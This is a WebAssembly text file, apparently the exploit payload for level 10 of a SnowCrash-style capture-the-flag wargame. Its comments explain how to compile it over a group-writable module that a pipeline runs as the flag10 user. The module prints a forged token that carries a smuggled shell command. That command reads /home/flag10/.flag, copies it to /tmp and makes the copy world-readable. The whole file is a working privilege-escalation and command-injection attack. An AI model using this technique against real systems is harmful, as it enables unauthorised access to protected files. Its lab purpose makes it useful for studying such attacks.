;; level10 boss payload (RECONSTRUCTED — recompile on the VM at defense).
;; Compile OVER the group-writable module with:
;;   wat2wasm enzo.wat -o /opt/snowcrash/level10/enzo.wasm
;; The pipeline runs `wasmtime enzo.wasm | qjs validate.js` as flag10, so this
;; module's stdout becomes the "token" validate.js reads. It just prints our
;; forged, signed token (see find_signature.py) on fd 1 and exits.
(module
  (import "wasi_snapshot_preview1" "fd_write"
    (func $fd_write (param i32 i32 i32 i32) (result i32)))
  (memory (export "memory") 1)
  ;; the token string (ends with \n), placed at byte offset 16
  (data (i32.const 16) "v1:; cat /home/flag10/.flag > /tmp/flag10.txt ; chmod 666 /tmp/flag10.txt ; #42:d0bf9a4f\0a")
  (func $_start (export "_start")
    (i32.store (i32.const 0) (i32.const 16))   ;; iovec.ptr = 16 (the string)
    (i32.store (i32.const 4) (i32.const 89))   ;; iovec.len = 89 (token + \n)
    ;; fd_write(fd=1 stdout, iovs=0, iovs_len=1, nwritten_ptr=8)
    (drop (call $fd_write (i32.const 1) (i32.const 0) (i32.const 1) (i32.const 8)))))
